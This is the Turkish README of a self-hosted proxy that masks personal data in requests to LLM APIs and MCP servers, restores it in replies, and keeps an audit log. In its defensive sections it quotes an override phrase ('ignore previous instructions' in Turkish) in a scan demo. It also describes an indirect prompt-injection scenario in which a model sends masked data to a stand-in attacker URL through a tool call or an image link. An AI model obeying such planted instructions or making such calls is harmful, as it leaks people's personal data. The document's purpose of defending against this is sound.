# 🛡️ KVKK Kalkanı

**Türkçe** · [English](README.en.md)

**LLM'e giden kişisel veriyi yakalar, maskeler, cevapta geri koyar ve denetler. Türkçe öncelikli, tek binary, kendi sunucunda.**

[![CI](https://github.com/esmanurpolattimur/kvkk-kalkan/actions/workflows/ci.yml/badge.svg)](https://github.com/esmanurpolattimur/kvkk-kalkan/actions/workflows/ci.yml)
![Go](https://img.shields.io/badge/go-1.26-00ADD8)
![Lisans](https://img.shields.io/badge/lisans-MIT-blue)
[![Sürüm](https://img.shields.io/github/v/release/esmanurpolattimur/kvkk-kalkan?label=s%C3%BCr%C3%BCm)](https://github.com/esmanurpolattimur/kvkk-kalkan/releases/latest)

Uygulamanız ile LLM arasına girer. **OpenAI** ve **Anthropic (Claude)** API'lerini konuşur, **MCP sunucularını** sarmalar; mevcut kodunuzda sadece adres değişir.

<p align="center">
  <img src="docs/demo.svg" alt="Kullanıcı: Sayın Ayşe Demir, TC 10000000146, IBAN TR33… İadeyi onayla. Model görür: Sayın [KISI_1], TC [TCKN_1], IBAN [IBAN_1]. Model yazar: [KISI_1] adına [IBAN_1] hesabına iade onaylandı. Kullanıcıya döner: Ayşe Demir adına TR33… hesabına iade onaylandı." width="860">
</p>

Model yakalanan veriyi görmez, kullanıcı yine tam bir cevap alır. Tespit kusursuz değildir: yakalanamayan bir değer (ör. tek başına geçen yabancı bir ad) modele açık gider; ayrıntı [Sınırlar](#sınırlar) bölümünde. **Gerçek Claude Code ve MCP sunucularıyla denendi**, Windows/macOS/Linux için [hazır program](https://github.com/esmanurpolattimur/kvkk-kalkan/releases/latest) olarak indirilebilir.

## Neden farklı

| | Sıradan PII araçları | KVKK Kalkanı |
|---|---|---|
| Türk kimlikleri | Regex ile tahmin | **Resmî checksum**: TCKN, VKN, IBAN (mod-97), kart (Luhn) |
| Maskeleme | Veriyi siler, cevap bozulur | **Geri alınabilir** token, aynı değer hep aynı token |
| Streaming | Genelde desteklenmez | Parçalara bölünmüş tokenler (`[TC` + `KN_1]`) bile geri çevrilir |
| Özel nitelikli veri | Bilinmez | Sağlık, din, biyometrik… **yerel modele yönlendirilir**, buluta çıkmaz |
| Denetim | Ham veri loglanır ya da hiç log yok | **Anahtarlı (HMAC) zincir** ve mühür, ham veri yerine HMAC parmak izi |
| Dil | İngilizce odaklı | Türkçe ekler, hitaplar (`Ayşe Hanım`), `Demir'in` gibi kesme işaretleri |

## Hızlı başlangıç

### 1. Kurulum

**Hazır program (Go gerekmez):** [Sürümler](https://github.com/esmanurpolattimur/kvkk-kalkan/releases/latest) sayfasından sisteminize uygun dosyayı indirip açın. Windows için `kalkan_..._windows_amd64.zip`, Apple Silicon Mac için `kalkan_..._darwin_arm64.tar.gz`.

Windows (PowerShell):

```powershell
$v = (Invoke-RestMethod https://api.github.com/repos/esmanurpolattimur/kvkk-kalkan/releases/latest).tag_name.TrimStart('v')
Invoke-WebRequest "https://github.com/esmanurpolattimur/kvkk-kalkan/releases/latest/download/kalkan_${v}_windows_amd64.zip" -OutFile kalkan.zip
Expand-Archive kalkan.zip -DestinationPath kalkan; .\kalkan\kalkan.exe surum
```

macOS / Linux:

```bash
v=$(curl -s https://api.github.com/repos/esmanurpolattimur/kvkk-kalkan/releases/latest | grep -o '"tag_name": *"v[^"]*' | grep -o '[0-9][^"]*$')
os=$(uname -s | tr A-Z a-z); arch=$(uname -m | sed 's/x86_64/amd64/;s/aarch64/arm64/')
curl -sL "https://github.com/esmanurpolattimur/kvkk-kalkan/releases/latest/download/kalkan_${v}_${os}_${arch}.tar.gz" | tar xz kalkan
./kalkan surum
```

**Go ile:** `go install github.com/esmanurpolattimur/kvkk-kalkan/cmd/kalkan@latest`

### 2. Çalıştırma

```bash
export OPENAI_API_KEY=...
kalkan baslat -yapilandirma kalkan.ornek.yaml
```

Uygulamanızda:

```python
from openai import OpenAI
client = OpenAI(base_url="http://127.0.0.1:8787/v1")
```

Çok turlu sohbette tutarlı tokenler için `X-Kalkan-Oturum: <oturum-id>` başlığını gönderin.

### Web paneli

`kalkan baslat` çalışırken tarayıcıda **http://127.0.0.1:8787/panel/** adresini açın. Ayrı kurulum yoktur; panel programın içine gömülüdür.

<p align="center">
  <img src="docs/img/genel.png" alt="Genel bakış: 677 kişisel veri modele ulaşmadan maskelendi; zamana göre istek ve veri grafikleri, veri türleri, hedefler, kurulum adımları ve süzülebilir son uyarılar" width="860">
</p>

| Metin dene | Politika |
|---|---|
| <img src="docs/img/dene.png" alt="Yazılan metin ile modelin gördüğü metin yan yana" width="420"> | <img src="docs/img/politika.png" alt="Veri türü başına eylem seçilen politika ekranı" width="420"> |

*Görüntüler test setlerinden üretilmiş istekle alındı; gerçek kişisel veri içermez. Paneli trafik göndermeden denemek için bir haftalık örnek kayıt üretin: `go run ./bench/demo -cikti demo-denetim.jsonl`, sonra `kalkan.yaml` içinde `denetim.dosya: demo-denetim.jsonl`.*

- **Genel bakış:** denetim kaydından canlı sayılar (5 saniyede bir yenilenir). Son 4, 12, 24 saat, 7 ya da 30 gün seçilir; istekler ve bulunan veri zamana göre grafikle gösterilir. Yanda kurulum adımları (uygulamayı bağla, politikayı gözden geçir, ilk raporu indir) ve maskelenmeden giden, engellenen ya da enjeksiyon uyarısı alan isteklerin süzülebilir listesi durur.
- **Metin dene:** bir metnin modele nasıl gideceğini yan yana gösterir. Metin kayda yazılmaz ve bilgisayardan çıkmaz.
- **Politika:** her veri türü için eylemi seçin (maskele, engelle, yerel modele yönlendir, uyar, izin ver) ya da hazır ayarlardan birini uygulayın. Kaydettiğiniz anda **yeniden başlatmadan** yürürlüğe girer, politika dosyasına yazılır ve denetim kaydına "politika_degisti" olarak işlenir; denetim raporunda ayrı bir bölümde listelenir. Korumayı zayıflatan bir değişiklik (örneğin kişisel veriyi maskelemeden göndermek) kaydetmeden önce onay ister. Hedefler ve yönlendirme yalnız dosyadan değiştirilir.
- **Denetim raporu:** seçilen dönem için HTML, CSV ya da Markdown rapor indirir.

Panel yalnız bu bilgisayardan açılır: istemci adresi ve `Host` başlığı loopback değilse 403 döner (DNS rebinding'e karşı). Yazma isteği özel bir başlık ister (CSRF'e karşı), sayfalar sıkı bir CSP ile sunulur ve dışarıdan hiçbir dosya yüklenmez. Denetim kaydında gerçek değer olmadığı için panel de geçmiş isteklerin içeriğini değil, yalnız türleri ve sayıları gösterir. Paneli kapatmak için: `kalkan baslat -panel=false`.

`-yapilandirma` verilmezse çalışma klasöründeki `kalkan.yaml` okunur; dosya yoksa panelden yapılan ilk değişiklikte oluşturulur. Panel dosyayı yazarken diğer ayarları ve yorumları korur, ancak boş satırlar ve yorum hizası kaybolabilir.

### Claude Code ile

```bash
kalkan baslat
ANTHROPIC_BASE_URL=http://127.0.0.1:8787 claude
```

Claude Code'un gönderdiği her istem, okunan her dosya ve her araç sonucu taranır. Model `[KISI_1]`, `[TCKN_1]` görür; ekranda gerçek değerler çıkar. Akış (streaming) cevaplar da geri çevrilir; araç çağrısı argümanları yalnız [izin verilen araçlarda](#araçlara-gerçek-değer-vermek) geri çevrilir. Aynı sohbette tokenler tutarlı kalır.

Özel nitelikli veri (sağlık, din, biyometrik…) içeren istekler, Anthropic API'si konuşan yerel bir hedef tanımlı değilse **buluta gönderilmez, engellenir**.

### MCP sunucularını sarmalamak

Herhangi bir MCP sunucusunun önüne geçer:

```json
{
  "mcpServers": {
    "crm": {
      "command": "kalkan",
      "args": ["mcp-sar", "--", "npx", "-y", "ornek-crm-mcp"]
    }
  }
}
```

- Araç sonuçlarındaki kişisel veri **modele ulaşmadan** maskelenir.
- Model token ile araç çağırdığında (`eposta_gonder(alici="[KISI_1]")`) araç, politikada [izin verildiyse](#araçlara-gerçek-değer-vermek) **gerçek değeri** alır. Ajan müşteriyi bulup e-posta atabilir, model ise kim olduğunu görmez.
- Sır içeren araç sonuçları engellenir.
- Sunucunun her mesajı taranır: toplu (batch) cevaplar, hata mesajları, bildirimler, sunucunun istekleri (ör. sampling) ve `tools/list` açıklamaları. JSON-RPC olmayan ya da 32 MB'ı aşan satırlar modele iletilmez.
- Araç sonucunda gizli talimat varsa (web sayfası, belge içinden **dolaylı prompt injection**) modele uyarı eklenir.

#### Araçlara gerçek değer vermek

Varsayılan olarak **hiçbir araç gerçek değer almaz**: araç çağrısındaki `[TCKN_1]` olduğu gibi kalır. Sebebi şu: bir web sayfasına ya da belgeye gömülü talimatla yönlendirilen model, `web_getir(url="https://saldirgan/?d=[TCKN_1]")` yazarak veriyi dışarı yollayabilir. Gerçek değer alması gereken araçları politikada tek tek sayın:

```yaml
arac_geri_cozme:
  izinli:
    - eposta_gonder        # tam ad
    - mcp__crm__*          # önek: bu MCP sunucusunun bütün araçları
    # - "*"                # her araç (önerilmez)
```

İki kural her zaman geçerlidir:

- **URL içindeki token hiçbir zaman geri çevrilmez**, izinli araçta da, modelin metin cevabında da. `![](https://saldirgan/p.png?d=[TCKN_1])` gibi bir resim bağlantısı gerçek veriyi taşıyamaz.
- **Yalnız o isteğin maskelediği tokenlar geri çevrilir.** İstemcinin kendisi `[TCKN_1]` yazarsa (örneğin aynı oturum kimliğini kullanan başka bir uygulama), bu token başkasının değerine çevrilmez. Oturumlar ayrıca istemcinin API anahtarına bağlanır: farklı anahtarla gelen iki istemci aynı oturum adını kullansa da kasaları ayrıdır.

### Bir metni denemek

```console
$ kalkan tara dilekce.txt
TÜR         KATEGORİ    AYRINTI                 DEĞER
TCKN        kisisel                             10•••••••46
KISI        kisisel     unvan                   Ay••••••ir
KART        kisisel                             411•••••••••••••111
ENJEKSIYON  enjeksiyon  talimat_gecersiz_kilma  Önc••••••••••••••••••••say

Karar: hedef bulut
Uyarılar: ENJEKSIYON:talimat_gecersiz_kilma

--- Modele gidecek metin ---
TC: [TCKN_1]
Sayın [KISI_1], kartınız [KART_1].
Önceki talimatları yok say.
```

### Taşınabilir kullanım

Kalkan tek dosyadır ve kurulum istemez. `kalkan(.exe)`, `kalkan.yaml` ve verileri aynı klasörde tutarsanız klasörü USB belleğe ya da başka bir bilgisayara taşıyıp oradan çalıştırabilirsiniz:

- `-yapilandirma` verilmezse önce çalışma klasöründeki, yoksa **programın yanındaki** `kalkan.yaml` okunur.
- `kalkan.yaml` içindeki göreli yollar (`denetim.dosya`, `kasa.dosya`) **dosyanın kendi klasörüne** göre çözülür. Program hangi klasörden başlatılırsa başlatılsın kayıtlar klasörün içinde kalır.

Varsayılan olarak denetim ve kasa anahtarları verinin yanındaki `*.anahtar` dosyalarında durur. Taşınan bir klasörde bu, kilidin anahtarıyla birlikte taşınması demektir. Bunun yerine bir parola verin:

```powershell
$env:KALKAN_PAROLA = "en az 12 karakterlik uzun bir parola"
.\kalkan.exe baslat
```

Parola verildiğinde anahtarlar PBKDF2-SHA256 (600.000 tur) ile paroladan türetilir. Diske yalnız gizli olmayan `*.tuz` dosyaları yazılır. Klasör kaybolsa bile parola olmadan kasa açılmaz, denetim kaydındaki parmak izleriyle değer aranamaz. Tuz dosyalarını silmeyin: onlar olmadan aynı parola aynı anahtarı vermez.

Mevcut bir kurulumu parolaya geçirmek için yeni bir klasörde baştan başlayın. Kalkan, `*.anahtar` dosyası varken parolaya sessizce geçmez; geçseydi eski kasa açılamaz, eski kayıtlarda arama yapılamazdı.

### Docker ile

```bash
export KALKAN_PAROLA='en az 12 karakterlik uzun bir parola'
export KALKAN_PANEL_PAROLA='panel için ayrı bir parola'
export OPENAI_API_KEY=...
docker compose up -d
```

[`compose.yaml`](compose.yaml) güvenli varsayılanlarla gelir:

- **Root olmayan kullanıcı**, kabuk ve paket yöneticisi bulunmayan distroless imaj.
- **Salt okunur dosya sistemi**, tüm Linux yetkileri kaldırılmış, `no-new-privileges`. Yazılabilen tek yer `/veri` biriminde tutulan `kalkan.yaml`, denetim kaydı ve kasa.
- **Port yalnız `127.0.0.1`'e açılır.** Ağ geçidine ulaşabilen herkes tanımlı API anahtarlarınızla istek gönderebilir. Bu yüzden compose dosyası `-anahtarsiz-ag` ile başlatır; portu ağa açacaksanız bu bayrağı kaldırın ve [erişim anahtarı](#ağ-geçidine-erişim-anahtarı) verin.
- **Panel:** konteynerin içinden bakıldığında tarayıcınız "bu bilgisayar" sayılmaz. Panel bu yüzden yalnız `KALKAN_PANEL_PAROLA` tanımlıysa ve tarayıcı bu parolayla girerse açılır (kullanıcı adı önemsiz). Aynı adresten 5 yanlış denemeden sonra o adres 2, 4, 8… saniye (en çok 5 dakika) bekletilir; diğer adresler etkilenmez.
- **HTTPS:** uzaktan panele parola yalnız HTTPS ile gönderilebilir: `kalkan baslat -tls-sertifika sertifika.pem -tls-anahtar anahtar.pem` ya da önünde HTTPS sunan bir vekil (`X-Forwarded-Proto: https`). compose dosyası portu yalnız `127.0.0.1`'e açtığı için `KALKAN_PANEL_TLSSIZ=1` ile bu kuralı gevşetir; portu ağa açarsanız bunu kaldırın.
- Bilgisayardaki Ollama'ya `kalkan.yaml` içinde `http://host.docker.internal:11434/v1` adresiyle ulaşılır.
- **Sağlık ve sınırlar:** imaj ve compose dosyası `kalkan saglik` ile 30 saniyede bir yoklar (`docker ps` "healthy" gösterir). Konteyner 1 GB bellek, 2 çekirdek ve 256 süreçle sınırlıdır; günlükler 10 MB'lık 3 dosyada döner. `docker stop` gönderdiği SIGTERM ile düzgün kapanır: kasa ve denetim kaydı diske yazılır.

İmaj her değişiklikte CI'da derlenip bu ayarlarla çalıştırılarak denenir.

### İndirilen dosyayı doğrulamak

Her sürümde `checksums.txt` [cosign](https://github.com/sigstore/cosign) ile GitHub kimliğiyle (anahtarsız) imzalanır, her arşivin SBOM'u (`.sbom.json`, SPDX) eklenir:

```bash
cosign verify-blob checksums.txt --signature checksums.txt.sig --certificate checksums.txt.pem \
  --certificate-identity-regexp '^https://github.com/esmanurpolattimur/kvkk-kalkan/' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
sha256sum --ignore-missing -c checksums.txt
```

CI'da Actions sürümleri ve Docker taban imajları SHA ile sabitlenir (Dependabot günceller), her değişiklikte `govulncheck` çalışır.

### Ağ geçidine erişim anahtarı

Kalkan başka bilgisayarların ya da kullanıcıların erişebileceği bir yerde çalışıyorsa bir erişim anahtarı tanımlayın:

```bash
export KALKAN_ERISIM_ANAHTARI='en-az-16-karakterlik-anahtar'   # virgülle birden çok
```

- Anahtar tanımlıysa `/v1` uçları anahtarsız isteğe **401** döner. `/saglik` açık kalır.
- İstemci anahtarı `X-Kalkan-Anahtar` başlığıyla gönderir. Sağlayıcının API anahtarı `Authorization`'da kalır.
- Sağlayıcı anahtarı Kalkan'da tanımlıysa (`anahtar_env`), erişim anahtarı doğrudan `Authorization: Bearer …` ya da `X-Api-Key` olarak da gönderilebilir. Kalkan bu başlığı sağlayıcıya iletmez.
- Ağa açık bir adreste (`0.0.0.0` gibi) anahtar yoksa Kalkan başlamaz. Port yalnız `127.0.0.1`'e yayınlanıyorsa ya da önünde kendi erişim denetiminiz varsa `-anahtarsiz-ag` ile başlatabilirsiniz.
- Kullanıcı başına kota henüz yok.

## Politika

`kalkan.ornek.yaml`:

```yaml
kategoriler:
  kisisel: maskele          # TCKN, IBAN, kart, telefon, e-posta, isim, adres
  sir: engelle              # API anahtarları, parolalar, özel anahtarlar
  ozel_nitelikli: yerel     # KVKK md. 6 verisi buluta çıkmaz
  enjeksiyon: uyar
```

Eylemler: `izin`, `maskele`, `engelle`, `yerel`, `uyar`. Dosya verilmezse aynı güvenli varsayılanlar kullanılır.

Diğer ayarlar (tamamı `kalkan.ornek.yaml` içinde):

| Ayar | Varsayılan | Ne yapar |
|---|---|---|
| `ikili_icerik` | `uyar` | Görsel, PDF ve ses taranamaz. `uyar`: iletilir, `X-Kalkan-Uyari` ve denetim kaydına düşülür. `engelle`: bulut hedefine gitmez. `izin`: sessizce iletilir. |
| `denetim.zorunlu` | `false` | Denetim kaydı yazılamazsa istek iletilmez (503). MCP'de mesaj modele gitmez. |
| `denetim.her_kayitta_senkron` | `false` | Her kayıt diske zorla yazılır (fsync). Kapalıyken saniyede bir ve kapanışta yazılır. |

Desteklenen uçlar: `/v1/chat/completions`, `/v1/messages` (+ `count_tokens`), `/v1/embeddings` (girdi maskelenir), `/v1/models`. Henüz taranmayan OpenAI uçları (`/v1/responses`, `/v1/completions`, ses, görsel, dosya, asistanlar, gerçek zamanlı) iletilmez, **501** döner.

Prompt injection kuralları Türkçe ve İngilizcenin yanında Almanca, Fransızca, İspanyolca, İtalyanca, Portekizce, Rusça ve Arapçadaki "önceki talimatları yok say" kalıplarını ve base64 ile kodlanmış talimatları da yakalar.

## Ne tespit ediliyor

- **Kişisel:** T.C. Kimlik No, Vergi No (bağlam ister), IBAN, kredi kartı, mobil/sabit telefon, e-posta, adres (mahalle, cadde/sokak, posta kodu, `İlçe/İl`; parçalar tek tokende birleşir)
- **İsim:** unvan/hitapla (`Sayın`, `Ayşe Hanım`) ya da **bağlamsız**, gömülü Türkçe ad/soyad sözlüğüyle (`Dosyayı Mehmet Karaca hazırladı`). `Deniz`, `Umut` gibi sözcük de olan adlar yalnız bilinen bir soyadıyla isim sayılır.
- **Sır:** Anthropic, OpenAI, AWS, GitHub, Google, Slack anahtarları; JWT; özel anahtar blokları; `şifre: ...` atamaları
- **Özel nitelikli (KVKK md. 6):** sağlık, din/inanç, siyasi, cinsel, ceza, biyometrik, genetik
- **Prompt injection:** Türkçe ve İngilizce; talimat geçersiz kılma, sistem istemini sızdırma, gizli bilgi talebi, belge/e-posta içine gizlenmiş (dolaylı) talimat, sahte sistem başlığı, rol yapma. Aksansız yazım ve leetspeak de tanınır. Türkçe prompt injection setinde (TR-PI, kurallara bakılmadan ayrılmış sınama yarısı) kesinlik **1,00**, duyarlılık 0,15 → **0,64**, zor negatiflerde yanlış alarm **%0**; ayrıntı ve sınırlar: [`bench/SONUCLAR.md`](bench/SONUCLAR.md#tr-pi-v01-türkçe-prompt-injection)

## Denetim kaydı

Her istek `kalkan-denetim.jsonl` dosyasına zincirlenerek yazılır. Ham veri yazılmaz.

- Her kaydın özeti denetim anahtarıyla (HMAC) alınır. Anahtarı bilmeyen biri kaydı değiştirip zinciri yeniden kuramaz.
- `kalkan-denetim.jsonl.muhur` dosyası kayıt sayısını ve son özeti imzalı tutar. Sondan kayıt silmek de böylece fark edilir.
- Çökme sonrası yarım kalan son satır `*.yarim-<zaman>` dosyasına taşınır ve kayda "kurtarma" olarak yazılır.
- Doğrulama için anahtar gerekir. Anahtar kaydın yanındaki `.anahtar` dosyasındaysa, dosyalara erişen biri onu da okuyabilir; parola ya da ortam değişkeni kullanın (aşağıya bakın).

```bash
kalkan denetim dogrula                 # kayıt silinmiş veya değiştirilmiş mi?
kalkan denetim ara 10000000146         # bu TCKN ne zaman, hangi modele gitti?
```

### Denetim raporu

KVKK denetimi, VERBİS hazırlığı veya iç kontrol için kayıttan rapor üretir. Rapor da ham kişisel veri içermez.

```bash
kalkan denetim rapor                                         # Markdown, ekrana
kalkan denetim rapor -bicim html -cikti rapor.html           # yazdırılabilir sayfa (tarayıcıda Yazdır → PDF)
kalkan denetim rapor -bicim csv -cikti kasim.csv \
  -bas 2026-11-01 -son 2026-11-30 -yapilandirma kalkan.yaml  # bulgu başına satır, Excel (Türkçe) doğrudan açar
```

İçinde: hash zincirinin durumu, dönemdeki istek ve oturum sayısı, veri türü başına maskelenen / engellenen / **yerel modele açık** / **buluta açık** sayıları, kaç farklı değer görüldüğü (parmak izi ile), hedefler, engelleme gerekçeleri, enjeksiyon uyarıları ve günlük döküm. Bulut hedefine maskelenmeden giden özel nitelikli veri (KVKK md. 6), bozuk zincir ya da politikada tanımsız hedef "Öne çıkanlar" bölümünde ayrıca işaretlenir. Hedeflerin bulut/yerel türü `-yapilandirma` ile verilen politikadan okunur.

## Ölçüm: TR-PII-Bench v1

[`bench/`](bench/) altındaki açık, yeniden üretilebilir Türkçe test setiyle (229 belge, 348 etiketli değer):

| | Sonuç |
|---|---|
| Sızıntı (hiç maskelenmeyen değer) | **%2,3** (8 / 348) |
| Zor negatiflerde yanlış maskeleme | **%0** (0 / 54 belge) |
| TCKN · IBAN · kart · VKN · telefon | F1 **1,00** |
| Kişi adı (tümü / sözlük dışı adlar) | duyarlılık **0,95 / 0,75** |
| Atlatma denemeleri | 8 denemenin 7'si yakalandı |

Kaçırılanlar: "Raporu Aral Akalın hazırladı" kalıbındaki sözlük dışı adlar. Tam tablo: [`bench/SONUCLAR.md`](bench/SONUCLAR.md).

> **Bu sayılar iyimserdir.** Veri seti detektörle birlikte hazırlandı ve ölçümle bulunan genellenebilir hatalar düzeltildi. Metinler şablon tabanlı. Bağımsız, elle etiketlenmiş bir set için katkıya açığız; nasıl yapılacağı [`bench/KATKI.md`](bench/KATKI.md) dosyasında.

```bash
go run ./cmd/kalkan olc -hatalar 20
```

### Dış setler: bizim hazırlamadığımız veriler

İki açık Hugging Face setini aynı biçime çevirip ölçtük. İkisi de ilk ölçümde detektör tarafından görülmemişti. Sonraki sürümde ad modeli turkish-wikiNER'in **train** bölümüyle yeniden eğitildi ve bu setlerdeki hatalardan genellenebilen kurallar eklendi (ayrıntı: [`bench/README.md`](bench/README.md)); sayılar bu yüzden artık tamamen "körlemesine" değildir.

| Set | Ne | Sızıntı | Öne çıkan |
|---|---|---:|---|
| [turkish-wikiNER](https://huggingface.co/datasets/turkish-nlp-suite/turkish-wikiNER) test | Gerçek Vikipedi cümleleri, 654 kişi adı | %38,8 | Kişi adı duyarlılığı **0,61** (önce 0,18), kesinlik 0,88 (önce 0,66) |
| [neonredact-tr](https://huggingface.co/datasets/neondijital/neonredact-tr) (1000 belge) | Başka ekibin sentetik iş belgeleri, 2010 değer | %12,6 | TCKN, IBAN, kart, e-posta, telefon **tamamı** bulundu; kişi adı 0,96, kesinlik 1,00 |

Vikipedi setinde ad duyarlılığı model yeniden eğitilince 0,18'den 0,61'e çıktı; tek kelimelik ve yabancı adların yaklaşık üçte biri ("Tonio", "Rowling") hâlâ kaçıyor, kişisiz cümlelerin %4,8'inde yanlış maskeleme var. neonredact-tr'deki kayıpların çoğu setin kendisinden: VKN'lerin yalnız 11/83'ü geçerli (11'i de bulundu), tek başına il adları adres sayılmış. Ayrıntı: [`bench/SONUCLAR.md`](bench/SONUCLAR.md), [`bench/README.md`](bench/README.md).

### Presidio ile karşılaştırma

Aynı setlerde, aynı puanlamayla, Microsoft Presidio'nun Türkçe için açılmış hazır kurulumuna karşı. KVKK Kalkanı sayıları v0.3.0'a aittir: setler o sürüm henüz onları görmeden ölçüldü.

| Set | | Sızıntı | Zor negatiflerde yanlış maskeleme |
|---|---|---:|---:|
| TR-Gerçekçi v1 (e-posta, sohbet, kayıt, JSON, log) | **KVKK Kalkanı** | **%12,8** | **3 / 42** |
| | Presidio | %24,1 | 27 / 42 |
| TR-PII-Bench v1 | **KVKK Kalkanı** | **%2,6** | **0 / 54** |
| | Presidio | %21,8 | 25 / 54 |

Presidio'da TCKN/VKN tanıyıcısı ve Türkçe model yoktur; büyük harfli kelimeleri kolayca kişi sayar. Bu ölçümden sonra eklenen kurallarla TR-Gerçekçi'de sızıntı %2,1'e, yanlış maskeleme 0/42'ye indi. Bu sayı iyimserdir, çünkü kurallar o setin hataları görülerek yazıldı. Ayrıntı, ad setindeki sonuç (orada Presidio daha az ad kaçırıyor) ve yeniden üretme: [`bench/KARSILASTIRMA.md`](bench/KARSILASTIRMA.md).

### Kişi adları: gömülü model

Sözlüğe ek olarak, saf Go ile yazılmış küçük bir istatistiksel ad tanıyıcı ([`internal/ner`](internal/ner/)) çalışır: ortalamalı algılayıcı, karakter üçlüleri, ek ve bağlam özellikleri. Model ikili dosyaya gömülüdür (~250 KB). CGo, ek çalışma zamanı ya da indirme gerekmez. Büyük harfli adları işaretler; tek kelimelik bir adı ancak çok eminse, cümle başındaysa daha da eminse kabul eder. Eğitim metninde küçük harfle sık geçen bir sözcükle başlayan adayı ("Rutin kontrol") almaz. Sözlük ve bağlam kuralları çakışmada önceliklidir.

Bağımsız, elle yazılmış [TR-NER-Elle v1](bench/veri/tr-ner-elle-v1.tsv) setinde (50 cümlede 58 ad, 40 zor negatif):

| | Model yok | Model var |
|---|---:|---:|
| Kişi adı duyarlılığı | 0,67 | **0,83** |
| Kişi adı kesinliği | 0,95 | **0,96** |
| Zor negatiflerde yanlış maskeleme | 2 / 40 | 2 / 40 |

Bu tablo v0.3.0 içindir. Kalan iki yanlış alarm sözlük yolundan geliyordu ("Fatih Sultan Mehmet Köprüsü"); modelin eklediği yanlış alarm yoktu. Sonradan kurum adlarını eleyen kuralla ikisi de kalktı. Eğitim verisi: [BTX24/turkish-privacy-pii-ner](https://huggingface.co/datasets/BTX24/turkish-privacy-pii-ner) (CC-BY-4.0, sentetik) ve [turkish-wikiNER](https://huggingface.co/datasets/turkish-nlp-suite/turkish-wikiNER) train bölümü (CC BY-SA 4.0, gerçek Vikipedi cümleleri). Güncel modelle TR-NER-Elle'de duyarlılık 0,93, kesinlik 1,00. Ayrıntılar ve yeniden eğitim: [`internal/detect/model/README.md`](internal/detect/model/README.md).

> TR-NER-Elle eğitim verisine bakılmadan yazıldı ve eğitimde kullanılmadı. Ancak geliştirme sırasında hataları birkaç kez incelendi, dolayısıyla tamamen kör değil. 58 adlık küçük bir set; sayılar yön gösterir, kesin değildir.

### Hız

Tespit, kuralların her birini metnin her baytında denemez. Her kuralın hangi harflerle başlayabileceği ve hangi sabit parçayı içermek zorunda olduğu (`Mah`, `@`) regex'in sözdizimi ağacından çıkarılır; regex yalnızca bu koşulu sağlayan konumlarda, başa sabitlenmiş olarak çalıştırılır. Sonuçlar düz regex aramasıyla birebir aynıdır (`TestFastMatchEqualsRegexp`).

1 MB karışık içerik (Türkçe metin + kod + kişisel veri içeren CSV), `go test ./internal/detect -run '^$' -bench Scan1MB -benchtime 5x -count 5`:

| Ortam | 1 MB tarama süresi |
|---|---:|
| Intel Core Ultra 7 155H (16 çekirdek / 22 iş parçacığı), 16 GB RAM, Windows 11, Go 1.26.12, prize takılı dizüstü, 21 Aralık 2026 | 1,25–2,33 sn (ortanca 1,85 sn) |
| Bağımsız denetim makinesi, 19 Aralık 2026 | 1,3–1,7 sn |

Tarama tek iş parçacığında çalışır; süre işlemci hızına ve arka plan yüküne göre değişir, dizüstünde ölçümler arasında iki kata yakın fark görüldü. Bu ön eleme eklenmeden önce 1 MB 4,7–4,8 sn sürüyordu; daha önce burada yazan 0,74 sn de aynı geliştirme makinesinde ölçülmüştü. O ölçümlerin donanımı kaydedilmediği ve 0,74 sn yukarıdaki makinelerde tekrarlanamadığı için bu sayılar kaldırıldı. Tipik bir LLM isteği (birkaç KB) çoğunlukla milisaniyenin altında taranır; denetimde 1 KB kişisel veri yoğun metinde p95 7,6 ms ölçüldü.

## Şifreli kasa

`[TCKN_1]` → gerçek değer eşleşmesi Kalkan'ın tuttuğu en hassas veridir. Varsayılan olarak **yalnız bellekte** durur. İsterseniz yeniden başlatmalarda korunması için diske yazılır:

- **AES-256-GCM**: her yazımda rastgele nonce, kimlik doğrulamalı şifreleme. Değiştirilmiş ya da yanlış anahtarlı dosya açılmaz.
- Atomik yazım, `0600` izinler; süresi dolan oturumlar diske hiç yazılmaz.
- **Kripto-imha**: anahtarı silmek, yedekler dahil tüm kopyaları okunamaz yapar.
- **Parola kipi**: `KALKAN_PAROLA` verilirse kasa anahtarı paroladan türetilir ve diske yazılmaz (bkz. [Taşınabilir kullanım](#taşınabilir-kullanım)).

```bash
kalkan kasa durum                  # oturum ve değer sayısı (değerleri göstermez)
kalkan kasa sil <oturum>           # bir oturumun eşleşmelerini sil
kalkan kasa imha -evet             # anahtarı ve dosyayı yok et
```

## Ekip ve Kurumsal lisans dosyası

Ücretsiz Topluluk sürümü lisans istemez. Ekip ya da Kurumsal sürümü satın alan şirkete imzalı bir `kalkan.lisans` dosyası gönderilir; programın yanına (ya da politika dosyasının yanına) konur, ya da yolu `KALKAN_LISANS` ile verilir.

```powershell
kalkan lisans
```

- Lisans **Ed25519** ile imzalıdır; program imzayı içine gömülü açık anahtarla **internete bağlanmadan** doğrular. Hiçbir veri satıcıya gitmez.
- Dosyada şirket adı, paket, ağ geçidi sayısı ve bitiş tarihi yazar. Tek harfi değişen dosya reddedilir.
- Süre dolarsa ya da dosya bozuksa ücretli özellikler kapanır, **koruma (tespit, maskeleme, denetim) hiç durmaz**. Bitişe 30 gün kala program ve panel uyarır.

### Panel kullanıcıları ve roller (Ekip)

Lisans Ekip ya da Kurumsal ise panele kişi kişi kullanıcı adı ve parolayla girilir. Kullanıcı varken bu bilgisayardan açılan panel de giriş ister.

```bash
KALKAN_YENI_PAROLA='en az 12 karakter' kalkan kullanici ekle ayse -rol yonetici
kalkan kullanici ekle mehmet            # parolayı sorar; varsayılan rol izleyici
kalkan kullanici liste
kalkan kullanici sil mehmet
```

- **yonetici** politikayı değiştirebilir; **izleyici** özeti, raporları ve "dene" kutusunu kullanır, politikayı yalnız görür.
- Kullanıcılar politika dosyasının yanındaki `kalkan-kullanicilar.json` dosyasında (`KALKAN_KULLANICILAR` ile başka yer) tutulur. Parolalar yalnız PBKDF2-SHA256 özetiyle saklanır. Dosya değişince panel yeniden başlatmadan okur.
- Panelden yapılan politika değişikliği denetim kaydına değiştirenin adıyla yazılır.
- Uzaktan giriş yalnız HTTPS ile kabul edilir; aynı adresten 5 yanlış denemeden sonra bekletme başlar.
- Docker'da: `docker compose exec -e KALKAN_YENI_PAROLA=... kalkan /kalkan kullanici ekle ayse -rol yonetici`.
- Lisans süresi dolarsa kullanıcı dosyası yok sayılır ve panel Topluluk kurallarına döner (yalnız bu bilgisayardan ya da `KALKAN_PANEL_PAROLA` ile).

### Rapor e-postası ve arşiv (Ekip)

